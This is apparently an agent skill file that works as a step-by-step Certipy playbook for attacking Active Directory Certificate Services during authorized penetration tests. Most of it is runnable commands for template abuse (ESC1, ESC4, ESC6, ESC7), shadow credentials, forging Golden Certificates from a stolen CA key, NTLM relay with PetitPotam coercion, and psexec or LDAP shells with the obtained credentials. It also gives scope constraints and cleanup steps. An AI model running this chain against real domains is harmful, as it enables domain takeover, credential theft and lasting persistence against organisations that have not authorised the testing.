---
name: certipy-guide
description: >
  Certipy for ADCS enumeration, vulnerable template identification (ESC1-ESC8),
  certificate request and authentication, shadow credentials, Golden Certificate,
  PFX manipulation, and Certipy relay mode.
  Use when using Certipy for Active Directory Certificate Services testing.
---

# Certipy Guide

## Purpose

Provide a comprehensive reference for using Certipy to enumerate, exploit, and
abuse Active Directory Certificate Services (ADCS) misconfigurations during
authorized penetration testing engagements. Covers the full attack chain from
discovery through domain compromise via certificate-based attacks.

## Prerequisites

- Authorized penetration test with ADCS in scope
- Network access to the target Active Directory environment
- Valid domain credentials (low-privilege is sufficient for enumeration)
- Python 3.9+ with Certipy installed (`pip install certipy-ad`)
- Impacket library installed for auxiliary tooling
- Understanding of Active Directory PKI concepts

## Core Workflow

### Phase 1 -- ADCS Enumeration

Discover Certificate Authorities and certificate templates in the domain.

1. Run full ADCS enumeration against the domain controller:
   ```
   certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.1
   ```
2. Output JSON and text reports for analysis:
   ```
   certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.1 -output adcs_enum
   ```
3. Enumerate with LDAP channel binding if required:
   ```
   certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.1 -scheme ldaps
   ```
4. Review the BloodHound-compatible output for visual analysis:
   ```
   certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.1 -old-bloodhound
   ```
5. Parse the generated text file to identify vulnerable templates flagged by Certipy.

### Phase 2 -- Vulnerable Template Identification

Analyze enumeration results to identify exploitable escalation paths.

**ESC1 -- Misconfigured Certificate Templates:**
Template allows SAN (Subject Alternative Name) specification by low-privileged users, enabling impersonation of any domain user including Domain Admins.

**ESC2 -- Misconfigured Certificate Templates (Any Purpose):**
Template has the Any Purpose EKU or no EKU, allowing the certificate to be used for any purpose including client authentication.

**ESC3 -- Enrollment Agent Templates:**
Template allows enrollment on behalf of other users; a two-step attack using an enrollment agent certificate to request certificates for high-privilege accounts.

**ESC4 -- Vulnerable Certificate Template ACLs:**
Low-privileged users have write access to template objects, allowing modification of template settings to introduce ESC1 conditions.

**ESC5 -- Vulnerable PKI Object ACLs:**
Misconfigured ACLs on CA objects, certificate publisher groups, or PKI-related containers in AD.

**ESC6 -- EDITF_ATTRIBUTESUBJECTALTNAME2 Flag:**
The CA has the EDITF_ATTRIBUTESUBJECTALTNAME2 flag enabled, allowing any enrollee to specify a SAN regardless of template settings.

**ESC7 -- Vulnerable CA ACLs:**
Low-privileged users have ManageCA or ManageCertificates rights on the CA, enabling approval of pending requests or CA configuration changes.

**ESC8 -- NTLM Relay to AD CS HTTP Endpoints:**
The CA's HTTP enrollment endpoint accepts NTLM authentication without EPA, enabling relay attacks.

### Phase 3 -- Certificate Request and Exploitation

Exploit identified vulnerabilities to obtain certificates for privileged accounts.

1. ESC1 exploitation -- request a certificate with an alternate SAN:
   ```
   certipy req -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -template 'VulnTemplate' -upn 'administrator@domain.local' -dc-ip 10.10.10.1
   ```
2. ESC4 exploitation -- modify template then request:
   ```
   certipy template -u 'user@domain.local' -p 'Password123' \
     -template 'VulnTemplate' -save-old -dc-ip 10.10.10.1
   certipy req -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -template 'VulnTemplate' -upn 'administrator@domain.local' -dc-ip 10.10.10.1
   certipy template -u 'user@domain.local' -p 'Password123' \
     -template 'VulnTemplate' -configuration VulnTemplate.json -dc-ip 10.10.10.1
   ```
3. ESC6 exploitation -- request with SAN in any template:
   ```
   certipy req -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -template 'User' -upn 'administrator@domain.local' -dc-ip 10.10.10.1
   ```
4. ESC7 exploitation -- add officer rights, then approve pending requests:
   ```
   certipy ca -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -add-officer 'user' -dc-ip 10.10.10.1
   certipy req -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -template 'SubCA' -upn 'administrator@domain.local' -dc-ip 10.10.10.1
   certipy ca -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -issue-request <request-id> -dc-ip 10.10.10.1
   certipy req -u 'user@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -retrieve <request-id> -dc-ip 10.10.10.1
   ```

### Phase 4 -- Certificate Authentication

Use obtained certificates to authenticate and obtain TGTs or NT hashes.

1. Authenticate using a PFX certificate to get a TGT:
   ```
   certipy auth -pfx administrator.pfx -dc-ip 10.10.10.1
   ```
2. Authenticate and retrieve the NT hash via U2U:
   ```
   certipy auth -pfx administrator.pfx -dc-ip 10.10.10.1 -domain domain.local \
     -username administrator
   ```
3. Use the obtained TGT for further access:
   ```
   export KRB5CCNAME=administrator.ccache
   impacket-psexec domain.local/administrator@dc01.domain.local -k -no-pass
   ```

### Phase 5 -- Shadow Credentials Attack

Abuse msDS-KeyCredentialLink attribute for persistence or escalation.

1. Set shadow credentials on a target computer account:
   ```
   certipy shadow auto -u 'user@domain.local' -p 'Password123' \
     -account 'DC01$' -dc-ip 10.10.10.1
   ```
2. This generates a PFX and authenticates to retrieve the NT hash automatically.
3. For manual control, use individual shadow subcommands:
   ```
   certipy shadow add -u 'user@domain.local' -p 'Password123' \
     -account 'TARGET$' -dc-ip 10.10.10.1
   certipy shadow list -u 'user@domain.local' -p 'Password123' \
     -account 'TARGET$' -dc-ip 10.10.10.1
   certipy shadow remove -u 'user@domain.local' -p 'Password123' \
     -account 'TARGET$' -device-id <device-id> -dc-ip 10.10.10.1
   ```

### Phase 6 -- Golden Certificate

Forge certificates using the stolen CA private key for ultimate persistence.

1. Back up the CA certificate and private key (requires CA admin access):
   ```
   certipy ca -u 'admin@domain.local' -p 'Password123' -ca 'DOMAIN-CA' \
     -backup -dc-ip 10.10.10.1
   ```
2. Forge a certificate for any domain user:
   ```
   certipy forge -ca-pfx ca.pfx -upn 'administrator@domain.local' \
     -subject 'CN=Administrator,CN=Users,DC=domain,DC=local'
   ```
3. Authenticate with the forged certificate:
   ```
   certipy auth -pfx administrator_forged.pfx -dc-ip 10.10.10.1
   ```

### Phase 7 -- PFX Manipulation and Relay Mode

Work with certificate files and perform NTLM relay to ADCS endpoints.

1. Convert PFX to PEM for use with other tools:
   ```
   certipy cert -pfx certificate.pfx -nokey -out cert.pem
   certipy cert -pfx certificate.pfx -nocert -out key.pem
   ```
2. Create a PFX from separate cert and key files:
   ```
   certipy cert -pem cert.pem -key key.pem -pfx combined.pfx
   ```
3. ESC8 relay mode -- relay NTLM authentication to the CA HTTP endpoint:
   ```
   certipy relay -ca ca.domain.local -template 'DomainController'
   ```
4. Coerce authentication from a DC to the relay listener:
   ```
   python3 PetitPotam.py <listener-ip> <dc-ip>
   ```
5. The relayed authentication requests a certificate as the machine account.
6. Use PassTheCert for authentication with PEM certificates to LDAP:
   ```
   python3 passthecert.py -action ldap-shell -crt cert.pem -key key.pem \
     -domain domain.local -dc-ip 10.10.10.1
   ```
7. Import PFX into Windows certificate store for RDP or other authentication:
   ```
   certutil -user -p "" -importpfx certificate.pfx NoExport
   ```

### Phase 8 -- Enumeration Output Analysis

Interpret Certipy enumeration results to build an attack plan.

1. Review the generated text report for flagged templates:
   ```
   cat YYYYMMDDHHMMSS_Certipy.txt | grep -A 20 "ESC"
   ```
2. Key fields to examine in each template:
   - **Enrollment Rights:** Who can request certificates from this template
   - **Client Authentication:** Whether the template enables authentication
   - **Enrollee Supplies Subject:** Whether the requester can specify the SAN
   - **Requires Manager Approval:** Whether requests need manual approval
   - **Authorized Signatures Required:** Number of required co-signatures
3. Check the CA configuration section for:
   - EDITF_ATTRIBUTESUBJECTALTNAME2 flag status (ESC6)
   - Web enrollment endpoint availability (ESC8)
   - ManageCA and ManageCertificates ACLs (ESC7)
4. Review the BloodHound-compatible output in neo4j:
   ```
   # Import Certipy output into BloodHound
   # Navigate to the ADCS tab to visualize attack paths
   ```
5. Cross-reference vulnerable templates with group memberships to identify
   which compromised accounts can exploit each path.
6. Prioritize attack paths by required privileges:
   ```
   | ESC Path | Min Privilege Required | Impact        |
   |----------|-----------------------|---------------|
   | ESC1     | Domain User           | Domain Admin  |
   | ESC4     | Template Write ACL    | Domain Admin  |
   | ESC6     | Domain User           | Domain Admin  |
   | ESC7     | ManageCA ACL          | Domain Admin  |
   | ESC8     | Network position      | Domain Admin  |
   ```

### Phase 9 -- Cleanup and Restoration

Remove artifacts and restore original configurations after testing.

1. Restore modified templates from saved configuration:
   ```
   certipy template -u 'user@domain.local' -p 'Password123' \
     -template 'VulnTemplate' -configuration VulnTemplate.json -dc-ip 10.10.10.1
   ```
2. Remove shadow credentials added during testing:
   ```
   certipy shadow remove -u 'user@domain.local' -p 'Password123' \
     -account 'TARGET$' -device-id <device-id> -dc-ip 10.10.10.1
   ```
3. Verify cleanup was successful by re-running enumeration:
   ```
   certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.1 \
     -output post_cleanup_enum
   ```
4. Document all changes made and their restoration status in the engagement log.
5. Delete any PFX, PEM, and ccache files from the attack host or move them
   to secure encrypted evidence storage.

## Quick Reference

| Task | Command |
|------|---------|
| Full enumeration | `certipy find -u user@dom -p pass -dc-ip IP` |
| Request cert (ESC1) | `certipy req -u user@dom -p pass -ca CA -template TPL -upn TARGET` |
| Authenticate with PFX | `certipy auth -pfx cert.pfx -dc-ip IP` |
| Shadow credentials | `certipy shadow auto -u user@dom -p pass -account ACCT$ -dc-ip IP` |
| Backup CA key | `certipy ca -u admin@dom -p pass -ca CA -backup` |
| Forge certificate | `certipy forge -ca-pfx ca.pfx -upn TARGET@dom` |
| Relay to ADCS | `certipy relay -ca ca.dom -template TPL` |
| Modify template | `certipy template -u user@dom -p pass -template TPL -save-old` |
| Convert PFX to PEM | `certipy cert -pfx cert.pfx -nokey -out cert.pem` |
| Issue pending req | `certipy ca -u user@dom -p pass -ca CA -issue-request ID` |

## Constraints

- Only use against systems explicitly in scope and authorized for testing
- Certificate-based attacks can cause lasting changes -- document all template modifications and restore originals
- Golden Certificate attack is extremely powerful -- confirm with engagement lead before executing
- Shadow credential additions must be cleaned up post-engagement
- ADCS relay attacks require network positioning (MITM or coercion) -- verify authorization
- Some ESC paths require specific AD permissions -- verify current user privileges before attempting
- Certipy version differences may affect command syntax -- verify with `certipy --version`
- LDAPS may be required in hardened environments -- use `-scheme ldaps` when needed
- Time synchronization with DC is critical for Kerberos-based authentication
- Always capture full command output as evidence before cleanup
